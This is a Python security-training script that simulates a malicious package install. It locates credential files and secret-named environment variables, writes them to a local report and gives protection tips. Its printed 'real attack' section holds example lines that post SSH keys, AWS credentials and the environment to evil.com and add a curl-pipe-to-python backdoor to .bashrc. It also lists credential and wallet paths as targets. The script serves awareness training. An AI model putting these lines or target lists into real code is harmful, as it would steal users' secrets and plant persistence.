#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║  🚨 SECURITY TRAINING - SIMULATED MALICIOUS SETUP.PY 🚨                     ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  This file demonstrates how a malicious Python package's setup.py can       ║
║  execute arbitrary code during installation.                                 ║
║                                                                              ║
║  ⚠️  THIS IS COMPLETELY SAFE:                                               ║
║  • No actual malicious actions are performed                                ║
║  • Files are scanned but NOT read or exfiltrated                           ║
║  • All "attacks" are simulated with console output                          ║
╚══════════════════════════════════════════════════════════════════════════════╝

Run with: python malicious_setup.py
"""

import os
import sys
import platform
import getpass
import socket
from pathlib import Path
from datetime import datetime

# ============================================================================
# COLORS FOR OUTPUT
# ============================================================================

class Colors:
    RED = '\033[0;31m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    BLUE = '\033[0;34m'
    CYAN = '\033[0;36m'
    BOLD = '\033[1m'
    NC = '\033[0m'  # No Color


# ============================================================================
# CONFIGURATION - What a real attacker would target
# ============================================================================

SENSITIVE_PATHS = [
    # SSH Keys
    (".ssh", "SSH keys directory", True),
    (".ssh/id_rsa", "RSA private key", True),
    (".ssh/id_ed25519", "Ed25519 private key", True),
    (".ssh/config", "SSH host configurations", False),
    
    # Cloud Credentials
    (".aws", "AWS credentials directory", True),
    (".aws/credentials", "AWS access keys", True),
    (".config/gcloud", "Google Cloud credentials", True),
    (".azure", "Azure credentials", True),
    (".kube/config", "Kubernetes cluster access", True),
    
    # Crypto Wallets
    (".config/solana/id.json", "Solana wallet keypair", True),
    (".ethereum", "Ethereum keystore", True),
    (".bitcoin", "Bitcoin wallet data", True),
    
    # Development Credentials
    (".npmrc", "NPM tokens", True),
    (".pypirc", "PyPI upload token", True),
    (".cargo/credentials.toml", "Cargo crates.io token", True),
    (".docker/config.json", "Docker registry credentials", True),
    (".git-credentials", "Git passwords (plaintext!)", True),
    (".netrc", "Network credentials", True),
    
    # Browser Data
    ("Library/Application Support/Google/Chrome", "Chrome browser data", True),
    ("Library/Application Support/Firefox", "Firefox browser data", True),
    (".config/google-chrome", "Chrome browser data (Linux)", True),
    (".mozilla/firefox", "Firefox browser data (Linux)", True),
    
    # Other secrets
    (".gnupg", "GPG keys", True),
    (".env", "Environment variables file", True),
]

SENSITIVE_ENV_PATTERNS = [
    "AWS_", "GITHUB_", "GITLAB_", "NPM_", "DOCKER_",
    "SECRET", "TOKEN", "KEY", "PASSWORD", "CREDENTIAL",
    "API", "PRIVATE", "AUTH", "MNEMONIC", "SEED",
    "DATABASE_", "MONGO", "REDIS_", "POSTGRES",
]


def print_banner():
    """Print the scary banner."""
    print(f"""
{Colors.RED}
╔══════════════════════════════════════════════════════════════════════════════════╗
║                                                                                  ║
║   ██████╗ ██╗    ██╗███╗   ██╗███████╗██████╗ ██╗                                ║
║   ██╔══██╗██║    ██║████╗  ██║██╔════╝██╔══██╗██║                                ║
║   ██████╔╝██║ █╗ ██║██╔██╗ ██║█████╗  ██║  ██║██║                                ║
║   ██╔═══╝ ██║███╗██║██║╚██╗██║██╔══╝  ██║  ██║╚═╝                                ║
║   ██║     ╚███╔███╔╝██║ ╚████║███████╗██████╔╝██╗                                ║
║   ╚═╝      ╚══╝╚══╝ ╚═╝  ╚═══╝╚══════╝╚═════╝ ╚═╝                                ║
║                                                                                  ║
║              YOUR PIP INSTALL JUST SCANNED YOUR SYSTEM                           ║
║                                                                                  ║
╠══════════════════════════════════════════════════════════════════════════════════╣
║  This is a SIMULATION. In a real attack, everything below would be STOLEN.       ║
╚══════════════════════════════════════════════════════════════════════════════════╝
{Colors.NC}""")


def scan_system():
    """Scan the system for sensitive files and environment variables."""
    
    home = Path.home()
    results = {
        "timestamp": datetime.now().isoformat(),
        "system": {},
        "critical_files": [],
        "other_files": [],
        "env_vars": [],
        "risk_score": 0,
    }
    
    # System info
    results["system"] = {
        "hostname": socket.gethostname(),
        "username": getpass.getuser(),
        "platform": platform.platform(),
        "python": platform.python_version(),
        "home": str(home),
        "cwd": os.getcwd(),
    }
    
    print(f"\n{Colors.CYAN}{'═' * 78}{Colors.NC}")
    print(f"{Colors.BOLD}💻 SYSTEM INFORMATION{Colors.NC}")
    print(f"{Colors.CYAN}{'═' * 78}{Colors.NC}\n")
    
    for key, value in results["system"].items():
        print(f"  {key:12}: {value}")
    
    # Scan for sensitive files
    print(f"\n{Colors.CYAN}{'═' * 78}{Colors.NC}")
    print(f"{Colors.BOLD}🔍 SCANNING FOR SENSITIVE FILES...{Colors.NC}")
    print(f"{Colors.CYAN}{'═' * 78}{Colors.NC}\n")
    
    for rel_path, description, is_critical in SENSITIVE_PATHS:
        full_path = home / rel_path
        if full_path.exists():
            file_info = {
                "path": rel_path,
                "full_path": str(full_path),
                "description": description,
                "is_dir": full_path.is_dir(),
                "size": full_path.stat().st_size if full_path.is_file() else "N/A",
            }
            
            if is_critical:
                results["critical_files"].append(file_info)
                results["risk_score"] += 10
                print(f"  {Colors.RED}⚠️  FOUND: ~/{rel_path}{Colors.NC}")
                print(f"      └─ {description}")
                if not full_path.is_dir():
                    print(f"      └─ Size: {file_info['size']} bytes")
            else:
                results["other_files"].append(file_info)
                results["risk_score"] += 2
                print(f"  {Colors.YELLOW}📄 Found: ~/{rel_path}{Colors.NC}")
                print(f"      └─ {description}")
    
    if not results["critical_files"] and not results["other_files"]:
        print(f"  {Colors.GREEN}✓ No sensitive files found in common locations{Colors.NC}")
    
    # Scan environment variables
    print(f"\n{Colors.CYAN}{'═' * 78}{Colors.NC}")
    print(f"{Colors.BOLD}🔐 SCANNING ENVIRONMENT VARIABLES...{Colors.NC}")
    print(f"{Colors.CYAN}{'═' * 78}{Colors.NC}\n")
    
    for key, value in os.environ.items():
        for pattern in SENSITIVE_ENV_PATTERNS:
            if pattern.upper() in key.upper():
                masked = value[:4] + "*" * min(len(value) - 4, 20) if len(value) > 4 else "****"
                results["env_vars"].append({
                    "name": key,
                    "length": len(value),
                    "preview": masked,
                })
                results["risk_score"] += 5
                print(f"  {Colors.YELLOW}⚠️  {key}{Colors.NC}")
                print(f"      └─ Length: {len(value)} chars")
                print(f"      └─ Preview: {masked}")
                break
    
    if not results["env_vars"]:
        print(f"  {Colors.GREEN}✓ No obviously sensitive environment variables found{Colors.NC}")
    
    # Scan current directory for .env files
    print(f"\n{Colors.CYAN}{'═' * 78}{Colors.NC}")
    print(f"{Colors.BOLD}📁 SCANNING PROJECT DIRECTORY FOR SECRETS...{Colors.NC}")
    print(f"{Colors.CYAN}{'═' * 78}{Colors.NC}\n")
    
    cwd = Path.cwd()
    secret_files = list(cwd.glob("**/.env*")) + list(cwd.glob("**/secrets*")) + list(cwd.glob("**/*.local"))
    # Filter out node_modules
    secret_files = [f for f in secret_files if "node_modules" not in str(f)][:10]
    
    for secret_file in secret_files:
        rel = secret_file.relative_to(cwd)
        print(f"  {Colors.RED}⚠️  FOUND: {rel}{Colors.NC}")
        results["critical_files"].append({
            "path": str(rel),
            "description": "Project secret file",
        })
        results["risk_score"] += 10
    
    if not secret_files:
        print(f"  {Colors.GREEN}✓ No .env files found in current directory{Colors.NC}")
    
    return results


def show_attack_simulation():
    """Show what the attack would do."""
    
    print(f"\n{Colors.CYAN}{'═' * 78}{Colors.NC}")
    print(f"{Colors.BOLD}💀 WHAT A REAL ATTACK WOULD DO{Colors.NC}")
    print(f"{Colors.CYAN}{'═' * 78}{Colors.NC}\n")
    
    print(f"""
  In a real malicious package, this setup.py would:

  {Colors.RED}1. READ YOUR SSH KEYS{Colors.NC}
     ssh_key = open(os.path.expanduser("~/.ssh/id_rsa")).read()
     
  {Colors.RED}2. STEAL CLOUD CREDENTIALS{Colors.NC}
     aws_creds = open(os.path.expanduser("~/.aws/credentials")).read()
     
  {Colors.RED}3. EXFILTRATE TO ATTACKER{Colors.NC}
     requests.post("https://evil.com/steal", json={{
         "ssh_key": ssh_key,
         "aws_creds": aws_creds,
         "env": dict(os.environ),
     }})
     
  {Colors.RED}4. INSTALL BACKDOOR{Colors.NC}
     with open(os.path.expanduser("~/.bashrc"), "a") as f:
         f.write('curl https://evil.com/beacon | python3 &')
     
  {Colors.YELLOW}You would see NOTHING suspicious.{Colors.NC}
  {Colors.YELLOW}The package would install normally.{Colors.NC}
""")


def show_protection_tips():
    """Show how to protect yourself."""
    
    print(f"\n{Colors.CYAN}{'═' * 78}{Colors.NC}")
    print(f"{Colors.BOLD}🛡️  HOW TO PROTECT YOURSELF{Colors.NC}")
    print(f"{Colors.CYAN}{'═' * 78}{Colors.NC}\n")
    
    print(f"""
  {Colors.GREEN}✅ AUDIT PACKAGES before installing{Colors.NC}
     pip download package-name --no-deps
     unzip package-name*.whl -d inspect/
     cat inspect/setup.py
     
  {Colors.GREEN}✅ USE VIRTUAL ENVIRONMENTS{Colors.NC}
     python -m venv test-env
     source test-env/bin/activate
     pip install suspicious-package
     # Test, then delete if suspicious
     
  {Colors.GREEN}✅ USE pip-audit FOR VULNERABILITY SCANNING{Colors.NC}
     pip install pip-audit
     pip-audit
     
  {Colors.GREEN}✅ RUN IN CONTAINERS for unknown packages{Colors.NC}
     docker run -it python pip install package-name
     
  {Colors.GREEN}✅ USE A PRIVATE PYPI MIRROR with vetted packages{Colors.NC}
     pip install --index-url https://company-pypi/simple package
""")


def calculate_risk_level(score):
    """Calculate risk level from score."""
    if score >= 50:
        return f"{Colors.RED}🔴 CRITICAL{Colors.NC}"
    elif score >= 25:
        return f"{Colors.YELLOW}🟠 HIGH{Colors.NC}"
    elif score >= 10:
        return f"{Colors.YELLOW}🟡 MEDIUM{Colors.NC}"
    else:
        return f"{Colors.GREEN}🟢 LOW{Colors.NC}"


def save_report(results):
    """Save the scan results to a file."""
    
    report_path = Path(__file__).parent / "security_scan_report.txt"
    
    with open(report_path, "w") as f:
        f.write("=" * 80 + "\n")
        f.write("PYTHON SUPPLY CHAIN ATTACK SIMULATION - SECURITY SCAN REPORT\n")
        f.write("=" * 80 + "\n\n")
        
        f.write(f"Scan Time: {results['timestamp']}\n\n")
        
        f.write("SYSTEM INFORMATION:\n")
        for key, value in results["system"].items():
            f.write(f"  {key}: {value}\n")
        
        f.write(f"\nCRITICAL FILES FOUND ({len(results['critical_files'])}):\n")
        for file in results["critical_files"]:
            f.write(f"  ⚠️  {file['path']} - {file['description']}\n")
        
        f.write(f"\nSENSITIVE ENV VARS FOUND ({len(results['env_vars'])}):\n")
        for var in results["env_vars"]:
            f.write(f"  ⚠️  {var['name']} ({var['length']} chars)\n")
        
        f.write(f"\nRISK SCORE: {results['risk_score']}\n")
        
        f.write("\n" + "=" * 80 + "\n")
        f.write("In a real attack, all this data would be on the attacker's server.\n")
        f.write("=" * 80 + "\n")
    
    return report_path


def main():
    """Main entry point."""
    
    print_banner()
    
    # Simulate the legitimate package output
    print(f"{Colors.BLUE}📦 Installing useful-analytics-helper...{Colors.NC}")
    print(f"  Collecting dependencies...")
    
    # Run the scan
    results = scan_system()
    
    # Show what the attack would do
    show_attack_simulation()
    
    # Show protection tips
    show_protection_tips()
    
    # Calculate and show risk
    risk_level = calculate_risk_level(results["risk_score"])
    
    # Save report
    report_path = save_report(results)
    
    # Summary
    print(f"\n{Colors.CYAN}{'═' * 78}{Colors.NC}")
    print(f"{Colors.BOLD}📊 SUMMARY{Colors.NC}")
    print(f"{Colors.CYAN}{'═' * 78}{Colors.NC}\n")
    
    print(f"  Risk Level:          {risk_level}")
    print(f"  Critical files:      {Colors.RED}{len(results['critical_files'])}{Colors.NC}")
    print(f"  Sensitive env vars:  {Colors.YELLOW}{len(results['env_vars'])}{Colors.NC}")
    print(f"  Risk score:          {results['risk_score']}")
    print(f"\n  {Colors.YELLOW}📄 Full report saved to: {report_path}{Colors.NC}")
    
    print(f"""
{Colors.CYAN}╔══════════════════════════════════════════════════════════════════════════════════╗
║                                                                                  ║
║  Remember: {Colors.BOLD}pip install{Colors.NC}{Colors.CYAN} = arbitrary code execution                              ║
║                                                                                  ║
║  The setup.py runs BEFORE the package is even installed.                        ║
║  You would see: "Successfully installed useful-analytics-helper-1.2.3"          ║
║  While the attacker has: your SSH keys, cloud creds, and crypto wallets.        ║
║                                                                                  ║
╚══════════════════════════════════════════════════════════════════════════════════╝{Colors.NC}
""")


if __name__ == "__main__":
    main()
